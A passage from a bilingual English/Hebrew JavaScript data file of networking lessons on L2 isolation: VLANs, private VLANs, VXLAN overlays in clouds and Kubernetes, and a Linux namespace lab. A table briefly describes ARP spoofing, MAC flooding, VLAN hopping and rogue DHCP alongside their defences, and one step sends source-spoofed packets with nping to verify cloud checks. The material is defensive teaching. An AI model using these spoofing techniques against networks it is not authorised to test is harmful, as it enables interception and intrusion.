      `<p>החברה קנתה firewall מרכזי וניתבה דרכו את כל ה-subnets. חודש אחר כך לפטופ במשרד נדבק ב-malware, ותוך שעה הוא סרק כל מכונה באותה רשת. בלוג של ה-firewall אין כלום. החוקים שלו תקינים. התעבורה פשוט אף פעם לא עברה דרכו.</p>
<p>כדי להבין איך זה קרה, יורדים ל-L2, השכבה שבה שכנים מדברים ישירות. בסוף השיעור תדע מי נחשב שכן, איך VLANs מפרידים בין שכנים, ומה נשאר מכל זה ב-VPC בענן וב-Kubernetes. ואז תבנה switch קטן על מכונת Linux אחת, ותראה ping נכשל בתוך אותו subnet.</p>`
    ),
    analogy: T(
      "A broadcast domain is one open-plan office: anyone can shout a question ('who has 10.0.0.5?') and everyone hears it. A VLAN puts up glass walls so the office becomes several rooms sharing one building. A private VLAN is a room where every desk has its own soundproof booth and can only talk to the door (the router). ARP spoofing is someone shouting 'I'm 10.0.0.1, give me your mail!' in an open-plan office.",
      "Broadcast domain הוא משרד open space אחד: כל אחד יכול לצעוק שאלה ('למי יש את 10.0.0.5?') וכולם שומעים. VLAN מקים קירות זכוכית, כך שהמשרד הופך לכמה חדרים באותו בניין. Private VLAN הוא חדר שבו לכל שולחן יש תא אטום משלו, והוא יכול לדבר רק עם הדלת (ה-router). ARP spoofing זה מישהו שצועק 'אני 10.0.0.1, תביאו לי את הדואר שלכם!' באמצע ה-open space."
    ),
    sections: [
      {
        h: T("Broadcast domains: who are your neighbors?", "Broadcast domains: מי השכנים שלך?"),
        body: T(
          `<p>At L2, messages are called frames, and they are delivered by <strong>MAC address</strong>, the address of the network card. So before a host can send to an IP in its own subnet, it must find the matching MAC. It broadcasts an ARP request ("who has 10.0.1.20? tell 10.0.1.10") to <code>ff:ff:ff:ff:ff:ff</code>, and every host in the same <strong>broadcast domain</strong> receives it. The owner answers, and from then on frames go straight from switch port to switch port: <strong>no router, no firewall, nothing in the middle</strong>.</p>
<p>You can see both parts on any Linux machine. The first command shows the neighbors it already knows, the second catches the question and the answer on the wire:</p>
<pre>$ ip neigh show                 # the ARP cache: your L2 neighbors
10.0.1.1  dev eth0 lladdr 0a:1b:2c:3d:4e:5f REACHABLE
10.0.1.20 dev eth0 lladdr 0a:9f:8e:7d:6c:5b STALE

$ sudo tcpdump -ni eth0 arp
ARP, Request who-has 10.0.1.20 tell 10.0.1.10, length 28
ARP, Reply 10.0.1.20 is-at 0a:9f:8e:7d:6c:5b, length 28</pre>
<p>Nobody in this exchange checked whether 10.0.1.10 is <em>allowed</em> to talk to 10.0.1.20. That's the isolation problem: two servers on the same L2 segment can always talk directly, whatever your central firewall says, because their traffic never reaches it. In an on-prem flat network with 2,000 hosts in one VLAN, one infected laptop can scan all 2,000, and can also send them false ARP answers (ARP poisoning).</p>
<p>The rule of thumb is <strong>one broadcast domain = one trust zone</strong>. If two things shouldn't trust each other, they shouldn't share L2. But they are often plugged into the same switch. How do we separate them without buying another one?</p>`,
          `<p>ב-L2 ההודעות נקראות frames, והן נשלחות לפי <strong>כתובת MAC</strong>, הכתובת של כרטיס הרשת. לכן לפני שמכונה יכולה לשלוח ל-IP באותו subnet, היא צריכה למצוא את ה-MAC המתאים. היא שולחת ARP request ב-broadcast ("למי יש את 10.0.1.20? תגיד ל-10.0.1.10") לכתובת <code>ff:ff:ff:ff:ff:ff</code>, וכל מכונה באותו <strong>broadcast domain</strong> מקבלת אותו. בעל הכתובת עונה, ומכאן ה-frames עוברים ישר מ-port ל-port ב-switch: <strong>בלי router, בלי firewall, בלי שום דבר באמצע</strong>.</p>
<p>את שני החלקים אפשר לראות על כל מכונת Linux. הפקודה הראשונה מציגה את השכנים שהמכונה כבר מכירה, והשנייה תופסת את השאלה והתשובה על הקו:</p>
<pre>$ ip neigh show                 # the ARP cache: your L2 neighbors
10.0.1.1  dev eth0 lladdr 0a:1b:2c:3d:4e:5f REACHABLE
10.0.1.20 dev eth0 lladdr 0a:9f:8e:7d:6c:5b STALE

$ sudo tcpdump -ni eth0 arp
ARP, Request who-has 10.0.1.20 tell 10.0.1.10, length 28
ARP, Reply 10.0.1.20 is-at 0a:9f:8e:7d:6c:5b, length 28</pre>
<p>אף אחד בשיחה הזו לא בדק אם ל-10.0.1.10 <em>מותר</em> לדבר עם 10.0.1.20. זו בעיית הבידוד: שני שרתים באותו סגמנט L2 תמיד יכולים לדבר ישירות, לא משנה מה ה-firewall המרכזי אומר, כי התעבורה שלהם אף פעם לא מגיעה אליו. ברשת on-prem שטוחה עם 2,000 מכונות ב-VLAN אחד, לפטופ נגוע אחד יכול לסרוק את כל ה-2,000, וגם לשלוח להן תשובות ARP מזויפות (ARP poisoning).</p>
<p>כלל האצבע: <strong>broadcast domain אחד = אזור אמון אחד</strong>. אם שני רכיבים לא אמורים לסמוך זה על זה, הם לא אמורים לחלוק L2. אבל הרבה פעמים שניהם מחוברים לאותו switch. איך מפרידים ביניהם בלי לקנות עוד אחד?</p>`
        )
      },
      {
        h: T("VLANs and private VLANs: many switches in one", "VLANs ו-private VLANs: הרבה switches בתוך אחד"),
        body: T(
          `<p>With a <strong>VLAN</strong> (IEEE 802.1Q). It adds a 4-byte tag with a 12-bit VLAN ID to each frame, so one physical switch behaves like up to <strong>4,094</strong> separate switches. Hosts in VLAN 10 and VLAN 20 cannot exchange frames. To talk, their traffic must go up to a router or a firewall (L3), which is exactly where you want to inspect it.</p>
<p>A switch port works in one of two modes. An <strong>access port</strong> belongs to one VLAN and its frames are untagged; that's where a server or a laptop connects. A <strong>trunk port</strong> carries many VLANs with tagged frames, from switch to switch or from a switch to a hypervisor.</p>
<p>Sometimes even one VLAN is too wide. <strong>Private VLANs</strong> (RFC 5517) isolate hosts <em>inside</em> one VLAN and one subnet. A <em>promiscuous</em> port, usually the gateway, talks to everyone. An <em>isolated</em> port talks only to promiscuous ports, and a <em>community</em> port talks to its own community and to promiscuous ports. Hosting providers use them so 200 customer servers can share one /24 without seeing each other.</p>
<p>VLANs decide who your neighbors are, but a hostile neighbor can still try to cheat the switch. L2 believes what a host says about itself, and the classic attacks all use that. Notice that every defense in the last column is configured on the switch, not on the hosts:</p>
<table>
<tr><th>Attack</th><th>How</th><th>Defense</th></tr>
<tr><td>ARP spoofing</td><td>send fake "10.0.1.1 is-at &lt;my MAC&gt;" replies to become man-in-the-middle</td><td>Dynamic ARP Inspection + DHCP snooping</td></tr>
<tr><td>MAC flooding</td><td>fill the switch CAM table so it floods all frames like a hub</td><td>port security: max N MACs per port</td></tr>
<tr><td>VLAN hopping (double tagging)</td><td>send frames with two 802.1Q tags on the native VLAN</td><td>don't use VLAN 1 / native VLAN for hosts, tag the native VLAN</td></tr>
<tr><td>Rogue DHCP</td><td>hand out yourself as the default gateway</td><td>DHCP snooping (trusted ports only)</td></tr>
</table>
<blockquote>⚠️ MAC filtering alone is not a security control: MAC addresses are trivially changed with <code>ip link set dev eth0 address ...</code>. Use it only together with 802.1X port authentication.</blockquote>
<p>All of this assumes that you own a switch. In the cloud you don't, so what is left of L2 there?</p>`,
          `<p>עם <strong>VLAN</strong> (תקן IEEE 802.1Q). הוא מוסיף לכל frame תג של 4 bytes עם VLAN ID של 12 bits, כך ש-switch פיזי אחד מתנהג כמו עד <strong>4,094</strong> switches נפרדים. מכונות ב-VLAN 10 וב-VLAN 20 לא יכולות להעביר frames אחת לשנייה. כדי לדבר, התעבורה שלהן חייבת לעלות ל-router או ל-firewall (שכבת L3), ובדיוק שם אתה רוצה לבדוק אותה.</p>
<p>כל port ב-switch עובד באחד משני מצבים. <strong>Access port</strong> שייך ל-VLAN אחד וה-frames בו בלי תג; לשם מחברים שרת או לפטופ. <strong>Trunk port</strong> נושא הרבה VLANs עם frames מתויגים, בין switches או בין switch ל-hypervisor.</p>
<p>לפעמים אפילו VLAN אחד רחב מדי. <strong>Private VLANs</strong> (RFC 5517) מבודדים מכונות <em>בתוך</em> VLAN אחד ו-subnet אחד. ה-port מסוג <em>promiscuous</em>, בדרך כלל זה של ה-gateway, מדבר עם כולם. ה-port מסוג <em>isolated</em> מדבר רק עם promiscuous, וה-port מסוג <em>community</em> מדבר עם הקהילה שלו ועם promiscuous. ספקי hosting משתמשים בזה כדי ש-200 שרתים של לקוחות שונים יחלקו <code>/24</code> אחד בלי לראות זה את זה.</p>
<p>ה-VLANs קובעים מי השכנים שלך, אבל שכן עוין עדיין יכול לנסות לרמות את ה-switch. L2 מאמין למה שמכונה מספרת על עצמה, וההתקפות הקלאסיות מנצלות את זה. שים לב שכל ההגנות בעמודה האחרונה מוגדרות על ה-switch, לא על המכונות:</p>
<table>
<tr><th>התקפה</th><th>איך</th><th>הגנה</th></tr>
<tr><td>ARP spoofing</td><td>שולחים תשובות מזויפות "10.0.1.1 is-at &lt;my MAC&gt;" כדי להפוך ל-man-in-the-middle</td><td>Dynamic ARP Inspection יחד עם DHCP snooping</td></tr>
<tr><td>MAC flooding</td><td>ממלאים את טבלת ה-CAM של ה-switch כדי שיציף כל frame כמו hub</td><td>port security: מקסימום N כתובות MAC ל-port</td></tr>
<tr><td>VLAN hopping (תג כפול)</td><td>שולחים frames עם שני תגי 802.1Q על ה-native VLAN</td><td>לא לשים מכונות על VLAN 1 או על ה-native VLAN, ולתייג גם אותו</td></tr>
<tr><td>Rogue DHCP</td><td>מחלקים את עצמך בתור default gateway</td><td>DHCP snooping (רק ports מהימנים)</td></tr>
</table>
<blockquote>⚠️ סינון MAC לבד הוא לא בקרת אבטחה: משנים כתובת MAC בקלות עם <code>ip link set dev eth0 address ...</code>. תשתמש בו רק יחד עם אימות ports ב-802.1X.</blockquote>
<p>כל זה מניח שיש לך switch. בענן אין לך, אז מה נשאר שם מ-L2?</p>`
        )
      },
      {
        h: T("L2 in the cloud and in Kubernetes: VXLAN and the missing broadcast", "L2 בענן וב-Kubernetes: VXLAN וה-broadcast שנעלם"),
        body: T(
          `<p>Very little, and that's good news. Public clouds don't give you a real L2 segment. In an AWS VPC the hypervisor (Nitro) answers ARP itself, broadcast and multicast are not forwarded, and every packet is checked against the network interface (ENI) it came from. This is called the <strong>source/destination check</strong>. So ARP spoofing another tenant, or even another instance in your own subnet, simply doesn't work. Azure and GCP behave similarly, and the isolation you configure starts at L3.</p>
<p>Under the hood, clouds and container networks build L2 themselves with <strong>overlays</strong>: the original L2 frame is wrapped in UDP and sent over the real L3 network, the underlay. The best-known overlay is <strong>VXLAN</strong> (RFC 7348). Its segment number, the VNI, has 24 bits, so there are about <strong>16 million</strong> segments instead of 4,094 VLANs. Here is one packet from the outside in:</p>
<pre>outer IP (node A -&gt; node B) | UDP dport 4789 | VXLAN hdr (VNI 42) | inner Ethernet | inner IP (pod -&gt; pod)
overhead: ~50 bytes  -&gt;  pod MTU 1450 on a 1500 underlay</pre>
<p>The nodes only see UDP between node A and node B; the Pod addresses are inside. The wrapping takes about 50 bytes, which is why the Pod's MTU is smaller than the node's.</p>
<p>In Kubernetes, Flannel and Cilium (in tunnel mode) use VXLAN between nodes (Linux default port 8472 for both). Calico can use VXLAN (4789) or IP-in-IP, and Cilium also supports Geneve (6081). An overlay <strong>is not a security boundary by itself</strong>: every Pod is in one big flat network unless NetworkPolicy (step 4) says otherwise, and VXLAN packets are not encrypted. If you need encryption between nodes, turn on WireGuard or IPsec in the CNI, the cluster's network plugin.</p>
<blockquote>⚠️ Production tip: here is a classic silent failure. Someone "tightens" the security groups between nodes and blocks the overlay port (UDP 8472 or 4789). Pods on the same node work, pods on different nodes time out. Always allow the overlay port between nodes, and only between nodes.</blockquote>
<p>You can't touch a cloud's L2, but you can build your own in a minute and watch the isolation work.</p>`,
          `<p>מעט מאוד, וזו חדשה טובה. עננים ציבוריים לא נותנים לך סגמנט L2 אמיתי. ב-VPC של AWS ה-hypervisor (שנקרא Nitro) עונה על ARP בעצמו, broadcast ו-multicast לא מועברים, וכל packet נבדק מול כרטיס הרשת הווירטואלי (ENI) שממנו הוא יצא. לבדיקה הזו קוראים <strong>source/destination check</strong>. לכן ARP spoofing ל-tenant אחר, או אפילו ל-instance אחר ב-subnet שלך, פשוט לא עובד. גם Azure ו-GCP מתנהגים ככה, והבידוד שאתה מגדיר מתחיל ב-L3.</p>
<p>מתחת לפני השטח, עננים ורשתות קונטיינרים בונים L2 בעצמם בעזרת <strong>overlays</strong>: ה-frame המקורי של L2 נעטף ב-UDP ונשלח מעל רשת ה-L3 האמיתית, ה-underlay. ה-overlay המוכר ביותר הוא <strong>VXLAN</strong> (RFC 7348). למספר הסגמנט שלו, ה-VNI, יש 24 bits, כלומר בערך <strong>16 מיליון</strong> סגמנטים במקום 4,094 VLANs. הנה packet אחד, מבחוץ פנימה:</p>
<pre>outer IP (node A -&gt; node B) | UDP dport 4789 | VXLAN hdr (VNI 42) | inner Ethernet | inner IP (pod -&gt; pod)
overhead: ~50 bytes  -&gt;  pod MTU 1450 on a 1500 underlay</pre>
<p>ה-nodes רואים רק UDP בין node A ל-node B; הכתובות של ה-Pod-ים נמצאות בפנים. העטיפה תופסת בערך 50 bytes, ולכן ה-MTU של ה-Pod קטן מזה של ה-node.</p>
<p>ב-Kubernetes, גם Flannel וגם Cilium (במצב tunnel) משתמשים ב-VXLAN בין nodes, ולשניהם ה-port הוא ברירת המחדל של Linux, 8472. Calico יכול להשתמש ב-VXLAN (ב-port 4789) או ב-IP-in-IP, ו-Cilium תומך גם ב-Geneve (ב-port 6081). Overlay <strong>הוא לא גבול אבטחה בפני עצמו</strong>: כל ה-Pod-ים נמצאים ברשת שטוחה אחת גדולה, אלא אם NetworkPolicy (שלב 4) אומרת אחרת, ו-packets של VXLAN לא מוצפנים. אם צריך הצפנה בין nodes, מדליקים WireGuard או IPsec ב-CNI, תוסף הרשת של ה-cluster.</p>
<blockquote>⚠️ טיפ לפרודקשן: זו תקלה שקטה קלאסית. מישהו "מהדק" את ה-security groups בין ה-nodes וחוסם את ה-port של ה-overlay (UDP 8472 או 4789). Pod-ים על אותו node עובדים, ו-Pod-ים על nodes שונים מקבלים timeout. תמיד לאפשר את ה-port של ה-overlay בין nodes, ורק בין nodes.</blockquote>
<p>ב-L2 של הענן אי אפשר לגעת, אבל אפשר לבנות אחד משלך בדקה ולראות את הבידוד עובד.</p>`
        )
      },
      {
        h: T("Prove it: two VLANs on one Linux bridge", "להוכיח שזה עובד: שני VLANs על bridge אחד ב-Linux"),
        body: T(
          `<p>Any Linux box can be a VLAN-aware switch (you need root, so use a throwaway VM). Network namespaces play the part of the hosts. The script creates three of them in the <strong>same subnet</strong>. Look at the last loop, where a and b go into VLAN 10 and c into VLAN 20:</p>
<pre>ip link add br0 type bridge vlan_filtering 1 &amp;&amp; ip link set br0 up
for n in a b c; do
  ip netns add $n
  ip link add veth-$n type veth peer name eth0 netns $n
  ip link set veth-$n master br0 up
  ip -n $n link set eth0 up
done
ip -n a addr add 10.0.0.1/24 dev eth0
ip -n b addr add 10.0.0.2/24 dev eth0
ip -n c addr add 10.0.0.3/24 dev eth0
for p in a:10 b:10 c:20; do
  n=\${p%:*}; v=\${p#*:}
  bridge vlan del dev veth-$n vid 1
  bridge vlan add dev veth-$n vid $v pvid untagged
done</pre>
<p>Now the test. All three have addresses in 10.0.0.0/24 and hang on the same bridge. Before you read the output, guess which ping fails:</p>
<pre>$ ip netns exec a ping -c1 -W1 10.0.0.2     # MUST SUCCEED (same VLAN)
1 packets transmitted, 1 received, 0% packet loss

$ ip netns exec a ping -c1 -W1 10.0.0.3     # MUST FAIL (VLAN 20)
From 10.0.0.1 icmp_seq=1 Destination Host Unreachable
1 packets transmitted, 0 received, +1 errors, 100% packet loss

$ ip netns exec a ip neigh                  # the ARP for .3 never got an answer
10.0.0.3 dev eth0 FAILED
10.0.0.2 dev eth0 lladdr 6a:... REACHABLE</pre>
<p>The ping to c failed even though it's in the same /24. <code>FAILED</code> in the ARP table is the L2 signature: the broadcast never reached c, so a never learned its MAC and had nowhere to send the frame. Clean up with <code>ip netns del a; ip netns del b; ip netns del c; ip link del br0</code>.</p>
<p>In a cloud VPC, the equivalent proof is that a spoofed packet goes nowhere. Send from an instance with a source IP that isn't its own (e.g. with <code>nping --source-ip</code>) and capture on the target: nothing arrives, because the source/destination check drops it.</p>
<p>Back to the infected laptop. The firewall was blind because all those machines were neighbors, and neighbors don't go through a router. Splitting the office into VLANs forces the traffic up to the firewall. What to remember: one broadcast domain is one trust zone, in the cloud your work starts at L3, and an overlay connects Pods but doesn't isolate them.</p>
<p>Once traffic has to go up to a router, the router can simply have no road to offer. That is <a href="#/lesson/iso-2-l3-subnets-routing">step 2, subnets and routing</a>. To see how a CNI builds the Pod network, read <a href="#/lesson/k8s-networking-cni">Kubernetes networking and CNI</a>.</p>`,
          `<p>כל מכונת Linux יכולה להיות switch שמכיר VLANs (צריך root, אז עדיף VM חד-פעמי). את תפקיד המכונות משחקים network namespaces. הסקריפט יוצר שלושה כאלה ב<strong>אותו subnet</strong>. הסתכל על הלולאה האחרונה, שבה a ו-b נכנסים ל-VLAN 10 ו-c נכנס ל-VLAN 20:</p>
<pre>ip link add br0 type bridge vlan_filtering 1 &amp;&amp; ip link set br0 up
for n in a b c; do
  ip netns add $n
  ip link add veth-$n type veth peer name eth0 netns $n
  ip link set veth-$n master br0 up
  ip -n $n link set eth0 up
done
ip -n a addr add 10.0.0.1/24 dev eth0
ip -n b addr add 10.0.0.2/24 dev eth0
ip -n c addr add 10.0.0.3/24 dev eth0
for p in a:10 b:10 c:20; do
  n=\${p%:*}; v=\${p#*:}
  bridge vlan del dev veth-$n vid 1
  bridge vlan add dev veth-$n vid $v pvid untagged
done</pre>
<p>ועכשיו הבדיקה. לשלושתם יש כתובות ב-<code>10.0.0.0/24</code>, ושלושתם מחוברים לאותו bridge. לפני שאתה קורא את הפלט, נחש איזה ping נכשל:</p>
<pre>$ ip netns exec a ping -c1 -W1 10.0.0.2     # MUST SUCCEED (same VLAN)
1 packets transmitted, 1 received, 0% packet loss

$ ip netns exec a ping -c1 -W1 10.0.0.3     # MUST FAIL (VLAN 20)
From 10.0.0.1 icmp_seq=1 Destination Host Unreachable
1 packets transmitted, 0 received, +1 errors, 100% packet loss

$ ip netns exec a ip neigh                  # the ARP for .3 never got an answer
10.0.0.3 dev eth0 FAILED
10.0.0.2 dev eth0 lladdr 6a:... REACHABLE</pre>
<p>ה-ping ל-c נכשל למרות שהוא באותו <code>/24</code>. המילה <code>FAILED</code> בטבלת ה-ARP היא החתימה של L2: ה-broadcast אף פעם לא הגיע ל-c, לכן a לא למד את ה-MAC שלו ולא היה לו לאן לשלוח את ה-frame. מנקים עם <code>ip netns del a; ip netns del b; ip netns del c; ip link del br0</code>.</p>
<p>ב-VPC בענן, ההוכחה המקבילה היא ש-packet מזויף לא מגיע לשום מקום. שולחים מ-instance עם source IP שהוא לא שלו (למשל עם <code>nping --source-ip</code>) ומסניפים על היעד: שום דבר לא מגיע, כי ה-source/destination check זורק אותו.</p>
<p>נחזור ללפטופ הנגוע. ה-firewall היה עיוור כי כל המכונות האלה היו שכנות, ושכנים לא עוברים דרך router. חלוקה של המשרד ל-VLANs מכריחה את התעבורה לעלות ל-firewall. מה לזכור: broadcast domain אחד הוא אזור אמון אחד, בענן העבודה שלך מתחילה ב-L3, ו-overlay מחבר Pod-ים אבל לא מבודד אותם.</p>
<p>ברגע שהתעבורה חייבת לעלות ל-router, אפשר פשוט לא לתת לה דרך. זה <a href="#/lesson/iso-2-l3-subnets-routing">שלב 2, על subnets ו-routing</a>. כדי לראות איך CNI בונה את הרשת של ה-Pod-ים, קרא את <a href="#/lesson/k8s-networking-cni">השיעור על הרשת ב-Kubernetes ועל CNI</a>.</p>`
        )
      }
    ],
    diagram: `  one Linux bridge (vlan_filtering=1)
  +--------------------------------------------+
  |  veth-a [pvid 10]  veth-b [pvid 10]  veth-c [pvid 20]
  +-----|------------------|------------------|-+
     ns a 10.0.0.1      ns b 10.0.0.2      ns c 10.0.0.3
        |<---- ARP ok ---->|                  |
        |------- ARP broadcast never crosses -X|
  cloud: node A --[UDP 8472/4789 VXLAN, VNI]--> node B  (overlay, not encryption)`,
    handsOn: [
      { cmd: "ip -d link show | grep -E 'vlan|vxlan' ; bridge vlan show", what: T("Show VLAN and VXLAN interfaces with their IDs, and which VLANs each bridge port carries.", "להציג ממשקי VLAN ו-VXLAN עם ה-IDs שלהם, ואילו VLANs כל port ב-bridge נושא.") },
      { cmd: "sudo tcpdump -ni eth0 arp or 'udp port 8472 or udp port 4789'", what: T("Watch ARP broadcasts and overlay (VXLAN) traffic on a node. On a Kubernetes node you'll see pod-to-pod traffic wrapped in UDP.", "לראות ARP broadcasts ותעבורת overlay (VXLAN) על node. על node של Kubernetes תראה תעבורת Pod ל-Pod עטופה ב-UDP.") },
      { cmd: "aws ec2 describe-instances --instance-ids i-0abc --query 'Reservations[].Instances[].SourceDestCheck'", what: T("Check the source/destination check. It should be true for everything except NAT instances and virtual appliances that really forward traffic.", "לבדוק את ה-source/destination check. הוא צריך להיות true לכל דבר חוץ מ-NAT instances ו-appliances וירטואליים שבאמת מעבירים תעבורה.") },
      { cmd: "ip netns exec a ping -c1 -W1 10.0.0.3", what: T("The lab test from the last section: must fail across VLANs even inside the same /24.", "בדיקת המעבדה מהפרק האחרון: חייבת להיכשל בין VLANs, גם בתוך אותו /24.") }
    ],
    mnemonic: T(
      "\"Same broadcast, same trust\". VLAN = glass walls in one office (4,094), VXLAN = the same walls shipped in UDP envelopes (16M), private VLAN = everyone in a booth, talking only to the door.",
      "\"אותו broadcast, אותו אמון\". VLAN = קירות זכוכית במשרד אחד (4,094), VXLAN = אותם קירות שנשלחים במעטפות UDP (16 מיליון), private VLAN = כל אחד בתא, ומדבר רק עם הדלת."
    ),
    pitfalls: [
      T("Treating the VXLAN overlay in Kubernetes as isolation. It connects every Pod to every Pod; isolation is NetworkPolicy's job.", "להתייחס ל-overlay של VXLAN ב-Kubernetes כאל בידוד. הוא מחבר כל Pod לכל Pod; בידוד זה התפקיד של NetworkPolicy."),
      T("Blocking the overlay UDP port between nodes while tightening SGs: cross-node pod traffic dies, same-node traffic still works, and debugging takes hours.", "לחסום את ה-port של ה-UDP של ה-overlay בין nodes בזמן הידוק SGs: תעבורת Pod-ים בין nodes מתה, תעבורה באותו node עדיין עובדת, והדיבאג לוקח שעות."),
      T("Relying on MAC filtering or 'hidden' VLANs. MACs are spoofable and VLAN hopping exists; control traffic at L3/L4 between VLANs.", "לסמוך על סינון MAC או על VLANs 'נסתרים'. אפשר לזייף MAC ו-VLAN hopping קיים; שולטים בתעבורה ב-L3/L4 בין ה-VLANs."),
      T("Disabling the source/destination check on ordinary instances 'to make routing work'. It re-enables spoofed traffic from that ENI.", "לכבות את ה-source/destination check על instances רגילים 'כדי שה-routing יעבוד'. זה מחזיר את האפשרות לשלוח תעבורה מזויפת מה-ENI הזה.")
    ],
    interview: [
      {
        q: T("Why can't you ARP-spoof in an AWS VPC, and what does that mean for your isolation design?", "למה אי אפשר לעשות ARP spoofing ב-VPC של AWS, ומה זה אומר לתכנון הבידוד שלך?"),
        a: T("The VPC isn't a real L2 network: the hypervisor answers ARP, broadcast isn't forwarded, and the source/destination check drops packets whose addresses don't belong to the ENI. So L2 attacks between instances don't work, and your isolation design starts at L3 (subnets, routes) and L4 (security groups).", "ה-VPC הוא לא רשת L2 אמיתית: ה-hypervisor עונה על ARP, broadcast לא מועבר, וה-source/destination check זורק packets שהכתובות שלהם לא שייכות ל-ENI. לכן התקפות L2 בין instances לא עובדות, ותכנון הבידוד מתחיל ב-L3 (subnets, routes) וב-L4 (security groups).")
      },
      {
        q: T("VLAN vs VXLAN: when do you meet each?", "VLAN מול VXLAN: איפה פוגשים כל אחד?"),
        a: T("VLANs (802.1Q, 12-bit ID, up to 4,094) segment physical switches on-prem and in data centers. VXLAN (24-bit VNI, about 16M segments) tunnels L2 frames over UDP across an L3 network: cloud providers, data center fabrics with EVPN, and Kubernetes CNIs between nodes. Neither encrypts; both are segmentation, not authorization.", "VLANs (802.1Q, ID של 12 bits, עד 4,094) מחלקים switches פיזיים ב-on-prem ובדאטה סנטרים. VXLAN (VNI של 24 bits, בערך 16 מיליון סגמנטים) מעביר frames של L2 בתוך UDP מעל רשת L3: ספקי ענן, fabrics של דאטה סנטר עם EVPN, ו-CNIs של Kubernetes בין nodes. אף אחד מהם לא מצפין; שניהם segmentation, לא authorization.")
      }
    ],
    quiz: [
      {
        q: T("Two hosts are in the same /24 but on different VLANs on the same switch. Ping between them...", "שתי מכונות באותו /24 אבל ב-VLANs שונים על אותו switch. Ping ביניהן..."),
        options: [T("Works, same subnet", "עובד, אותו subnet"), T("Fails: ARP broadcasts don't cross VLANs, so neither learns the other's MAC", "נכשל: ARP broadcasts לא חוצים VLANs, אז אף אחד לא לומד את ה-MAC של השני"), T("Works but slowly", "עובד, אבל לאט"), T("Works only for TCP", "עובד רק ל-TCP")],
        answer: 1,
        explain: T("Different VLAN means different broadcast domain. Without a router between them, ARP fails and you see 'Destination Host Unreachable'.", "VLAN שונה אומר broadcast domain שונה. בלי router ביניהן, ה-ARP נכשל ורואים 'Destination Host Unreachable'.")
      },
      {
        q: T("After tightening node security groups, pods on the same node talk fine but pods on different nodes time out (Flannel VXLAN). Most likely cause?", "אחרי הידוק ה-security groups של ה-nodes, Pod-ים על אותו node מדברים בסדר אבל Pod-ים על nodes שונים מקבלים timeout (Flannel עם VXLAN). מה הסיבה הסבירה?"),
        options: [T("CoreDNS is down", "CoreDNS למטה"), T("UDP 8472 between nodes is now blocked", "UDP 8472 בין ה-nodes חסום עכשיו"), T("The pods ran out of memory", "ל-Pod-ים נגמר הזיכרון"), T("A NetworkPolicy was deleted", "NetworkPolicy נמחקה")],
        answer: 1,
        explain: T("Cross-node pod traffic is encapsulated in VXLAN over UDP 8472 (Linux default, used by Flannel). Same-node traffic never leaves the node, so it keeps working.", "תעבורת Pod-ים בין nodes עטופה ב-VXLAN מעל UDP 8472 (ברירת המחדל ב-Linux, ו-Flannel משתמש בה). תעבורה באותו node לא יוצאת ממנו, אז היא ממשיכה לעבוד.")
      },
      {
        q: T("Which switch feature stops a host from claiming to be the default gateway via fake ARP replies?", "איזו יכולת של switch מונעת ממכונה להתחזות ל-default gateway עם תשובות ARP מזויפות?"),
        options: [T("Spanning Tree", "Spanning Tree"), T("Dynamic ARP Inspection (with DHCP snooping)", "Dynamic ARP Inspection (יחד עם DHCP snooping)"), T("Jumbo frames", "Jumbo frames"), T("LACP", "LACP")],
        answer: 1,
        explain: T("DAI validates ARP packets against the DHCP snooping binding table (IP-MAC-port) and drops forged ones.", "DAI בודק packets של ARP מול טבלת ה-bindings של DHCP snooping (IP, MAC ו-port) וזורק את המזויפים.")
      }
    ],
    related: ["iso-0-map", "iso-2-l3-subnets-routing", "k8s-networking-cni", "linux-namespaces-hands-on", "net-osi-tcpip"]
  });

  // ------------------------------------------------------------------ iso-2: L3
  INFRA.lessons.push({
    id: "iso-2-l3-subnets-routing",
    track: "networking",
    order: 142,
    icon: "🛣️",
    level: 2,
    minutes: 14,
    title: T("Isolation step 2: L3 (VPCs, subnets, route tables, NAT, peering)", "בידוד שלב 2: L3 (VPC-ים, subnets, route tables, NAT, peering)"),
    tldr: T(
      "At L3 the strongest rule is the simplest: no route, no reach. A subnet is 'public' or 'private' only because of its route table; data subnets get no route to the internet at all; peering is non-transitive and requires non-overlapping CIDRs; a Transit Gateway with separate route tables lets you decide which VPCs may see each other.",
      "ב-L3 הכלל הכי חזק הוא גם הכי פשוט: אין route, אין גישה. Subnet הוא 'ציבורי' או 'פרטי' רק בגלל ה-route table שלו; subnets של data לא מקבלים route לאינטרנט בכלל; peering הוא לא טרנזיטיבי ודורש CIDRs שלא חופפים; ו-Transit Gateway עם route tables נפרדות מאפשר לך להחליט אילו VPC-ים רואים זה את זה."
    ),
    intro: T(
      `<p>An auditor asks whether developers can reach the production database. The team shows a diagram with a box called "private subnet", and everybody relaxes. Then somebody on a dev machine tries the address of the prod database and gets a password prompt.</p>
<p>In the network, a subnet is public, private or isolated for one reason only: the routes in its route table. In this step you'll learn to read those tables, to decide which networks may see each other at all, and to prove that a route you don't want really doesn't exist.</p>`,
      `<p>מבקר שואל אם מפתחים יכולים להגיע ל-DB של פרודקשן. הצוות מראה לו דיאגרמה עם מלבן בשם "private subnet", וכולם נרגעים. ואז מישהו על מכונת dev מנסה את הכתובת של ה-DB של prod, ומקבל בקשה לסיסמה.</p>
<p>מבחינת הרשת, subnet הוא ציבורי, פרטי או מבודד מסיבה אחת בלבד: ה-routes ב-route table שלו. בשלב הזה תלמד לקרוא את הטבלאות האלה, להחליט אילו רשתות בכלל רואות זו את זו, ולהוכיח ש-route שאתה לא רוצה באמת לא קיים.</p>`
    ),
    analogy: T(
      "Routes are roads. A firewall is a guard at a door, but if no road leads to the building, no guard is needed, and a guard who falls asleep doesn't matter. Peering is a private bridge between two neighborhoods (and you can't cross two bridges in a row). A Transit Gateway is a highway interchange where you choose which exits each neighborhood gets.",
      "Routes הם כבישים. Firewall הוא שומר בדלת, אבל אם אין כביש שמגיע לבניין, לא צריך שומר, ושומר שנרדם לא משנה כלום. Peering הוא גשר פרטי בין שתי שכונות (ואי אפשר לחצות שני גשרים ברצף). Transit Gateway הוא מחלף שבו אתה בוחר לאילו יציאות כל שכונה מקבלת גישה."
    ),
    sections: [
      {
        h: T("No route = no reach", "אין route = אין גישה"),
        body: T(
          `<p>A packet arrives only if every hop on the way has a route toward the destination, <em>and</em> the reply has a route back. In the cloud, routes are enforced by the provider's fabric, outside your VMs. Nothing an attacker does inside an instance can add a path that the route table doesn't have. That makes routing the most robust isolation tool you have, and the most under-used.</p>
<p>Here are two route tables from the same VPC, one for the data subnet and one for the app subnet. Compare how many lines each one has:</p>
